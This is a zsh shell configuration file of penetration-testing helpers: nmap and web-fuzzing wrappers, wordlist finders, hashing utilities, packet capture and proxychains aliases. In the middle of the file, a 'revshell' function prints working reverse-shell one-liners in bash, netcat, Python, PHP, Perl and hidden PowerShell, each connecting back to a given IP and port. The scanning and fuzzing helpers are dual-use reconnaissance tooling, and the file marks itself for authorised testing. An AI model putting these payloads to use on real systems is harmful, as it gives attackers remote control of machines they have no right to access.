# 55-security.zsh — pentest workflow helpers (authorised targets only).

# ------------------------------------------------------------ nmap scan ----
scan() {
  emulate -L zsh
  local target=$1 type=${2:-quick}
  [[ -n $target ]] || {
    print -u2 "usage: scan <host|cidr> [quick|full|udp|vuln|web]"
    return 1
  }
  local safe=${target//[^A-Za-z0-9._-]/_}
  local dir="$HOME/scans/${safe}-$(date +%Y%m%d-%H%M%S)"
  mkdir -p "$dir"

  local -a runner args
  if (( ${ZSH_SCAN_SUDO:-0} )); then runner=(sudo nmap); else runner=(nmap); fi

  case $type in
    quick) args=(-T4 --top-ports 1000 -sV -sC) ;;
    full)  args=(-p- -T4 -sV -sC) ;;
    udp)   args=(-sU --top-ports 200 -T4) ;;
    vuln)  args=(-sV --script vuln) ;;
    web)   args=(-p 80,443,8000,8080,8443,8888 -sV \
                 --script http-title,http-headers,http-enum) ;;
    *)
      print -u2 "unknown scan type: $type"
      return 1 ;;
  esac

  print -r -- "target: $target"
  print -r -- "type:   $type"
  print -r -- "output: $dir"
  "${runner[@]}" "${args[@]}" -oA "$dir/$safe" "$target"
}

nf()   { scan "$1" full; }
nu()   { scan "$1" udp; }
nv()   { scan "$1" vuln; }
nweb() { scan "$1" web; }

# --------------------------------------------------------- web fuzzing -----
_wordlist_default() {
  emulate -L zsh
  local f
  for f in \
    /usr/share/wordlists/dirb/common.txt \
    /usr/share/dirb/wordlists/common.txt \
    /usr/share/seclists/Discovery/Web-Content/common.txt \
    "$HOME/wordlists/common.txt"
  do
    [[ -r $f ]] && { print -r -- "$f"; return 0; }
  done
  return 1
}

gbdir() {
  emulate -L zsh
  [[ -n $1 ]] || { print -u2 "usage: gbdir <url> [wordlist]"; return 1; }
  local wl=${2:-$(_wordlist_default)} || {
    print -u2 "no wordlist found; pass one explicitly"
    return 1
  }
  gobuster dir -u "$1" -w "$wl" -t 40 --no-error
}

gbdns() {
  emulate -L zsh
  [[ -n $1 ]] || { print -u2 "usage: gbdns <domain> [wordlist]"; return 1; }
  local wl=${2:-/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt}
  [[ -r $wl ]] || { print -u2 "wordlist not found: $wl"; return 1; }
  gobuster dns -d "$1" -w "$wl" -t 40 --no-error
}

ffufdir() {
  emulate -L zsh
  [[ -n $1 ]] || { print -u2 "usage: ffufdir <url> [wordlist]"; return 1; }
  local wl=${2:-$(_wordlist_default)} || {
    print -u2 "no wordlist found; pass one explicitly"
    return 1
  }
  ffuf -u "${1%/}/FUZZ" -w "$wl" -mc 200,204,301,302,307,401,403 -t 40
}

ffufvhost() {
  emulate -L zsh
  [[ -n $1 && -n $2 ]] || { print -u2 "usage: ffufvhost <url> <domain> [wordlist]"; return 1; }
  local wl=${3:-/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt}
  [[ -r $wl ]] || { print -u2 "wordlist not found: $wl"; return 1; }
  ffuf -u "$1" -H "Host: FUZZ.$2" -w "$wl" -fs 0 -t 40
}

wordlists() {
  emulate -L zsh
  print -r -- "== /usr/share/wordlists =="
  ls -lah /usr/share/wordlists 2>/dev/null
  print -r -- $'\n== ~/wordlists =='
  ls -lah "$HOME/wordlists" 2>/dev/null
}

rockyou() {
  emulate -L zsh
  local f
  for f in /usr/share/wordlists/rockyou.txt /usr/share/wordlists/rockyou.txt.gz "$HOME/wordlists/rockyou.txt"; do
    [[ -r $f ]] && { print -r -- "$f"; return 0; }
  done
  print -u2 "rockyou.txt not found"
  return 1
}

# ------------------------------------------------------------- payloads ----
revshell() {
  emulate -L zsh
  local ip=$1 port=$2 kind=${3:-all}
  [[ -n $ip && -n $port ]] || {
    print -u2 "usage: revshell <ip> <port> [bash|python|nc|powershell|php|perl|all]"
    return 1
  }
  [[ $port == <-> ]] || { print -u2 "invalid port"; return 1; }
  print -u2 "# use only against systems you are authorised to test"
  _rs_bash()  { print -r -- "bash -i >& /dev/tcp/$ip/$port 0>&1"; }
  _rs_nc()    { print -r -- "rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc $ip $port > /tmp/f"; }
  _rs_py()    { print -r -- "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"$ip\",$port));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'"; }
  _rs_php()   { print -r -- "php -r '\$s=fsockopen(\"$ip\",$port);exec(\"/bin/sh -i <&3 >&3 2>&3\");'"; }
  _rs_perl()  { print -r -- "perl -e 'use Socket;\$i=\"$ip\";\$p=$port;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in(\$p,inet_aton(\$i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'"; }
  _rs_ps()    { print -r -- "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"\$c=New-Object System.Net.Sockets.TCPClient('$ip',$port);\$s=\$c.GetStream();[byte[]]\$b=0..65535|%{0};while((\$i=\$s.Read(\$b,0,\$b.Length)) -ne 0){\$d=(New-Object Text.ASCIIEncoding).GetString(\$b,0,\$i);\$r=(iex \$d 2>&1|Out-String);\$r2=\$r+'PS '+(pwd).Path+'> ';\$sb=([text.encoding]::ASCII).GetBytes(\$r2);\$s.Write(\$sb,0,\$sb.Length);\$s.Flush()};\$c.Close()\""; }

  case $kind in
    bash)       _rs_bash ;;
    python|py)  _rs_py ;;
    nc)         _rs_nc ;;
    powershell|ps) _rs_ps ;;
    php)        _rs_php ;;
    perl)       _rs_perl ;;
    all)
      print -r -- "--- bash ---";       _rs_bash
      print -r -- "--- python3 ---";    _rs_py
      print -r -- "--- nc ---";         _rs_nc
      print -r -- "--- php ---";        _rs_php
      print -r -- "--- perl ---";       _rs_perl
      print -r -- "--- powershell ---"; _rs_ps ;;
    *)
      print -u2 "unknown type: $kind"; return 1 ;;
  esac
}

# -------------------------------------------------------------- hashing ----
hashsum() {
  emulate -L zsh
  (( $# )) || { print -u2 "usage: hashsum <file...>"; return 1; }
  local f
  for f in "$@"; do
    [[ -r $f ]] || { print -u2 "cannot read: $f"; continue; }
    print -r -- "== $f =="
    md5sum "$f"
    sha1sum "$f"
    sha256sum "$f"
    sha512sum "$f"
  done
}

hashstr() {
  emulate -L zsh
  [[ -n $1 ]] || { print -u2 "usage: hashstr <string>"; return 1; }
  print -r -- "md5:    $(printf %s "$1" | md5sum | cut -d' ' -f1)"
  print -r -- "sha1:   $(printf %s "$1" | sha1sum | cut -d' ' -f1)"
  print -r -- "sha256: $(printf %s "$1" | sha256sum | cut -d' ' -f1)"
  print -r -- "sha512: $(printf %s "$1" | sha512sum | cut -d' ' -f1)"
}

hexenc() {
  if (( $# )); then print -rn -- "$*" | xxd -p; else xxd -p; fi
}
hexdec() {
  if (( $# )); then print -rn -- "$*" | xxd -r -p; else xxd -r -p; fi
}

# -------------------------------------------------------------- capture ----
sniff() {
  emulate -L zsh
  local iface=${1:-any}
  print -r -- "tcpdump on $iface (Ctrl-C to stop)"
  sudo tcpdump -i "$iface" -nn -vv
}

pcap() {
  emulate -L zsh
  local iface=${1:-any} out="capture-$(date +%Y%m%d-%H%M%S).pcap"
  print -r -- "writing $out on $iface (Ctrl-C to stop)"
  sudo tcpdump -i "$iface" -nn -w "$out"
}

# --------------------------------------------------------------- extras ----
proxy() {
  emulate -L zsh
  if (( $+commands[proxychains4] )); then
    proxychains4 "$@"
  elif (( $+commands[proxychains] )); then
    proxychains "$@"
  else
    print -u2 "proxychains not installed: sudo apt install proxychains4"
    return 1
  fi
}

alias msf='msfconsole -q'
alias burp='burpsuite'
(( $+commands[searchsploit] )) && alias se='searchsploit'
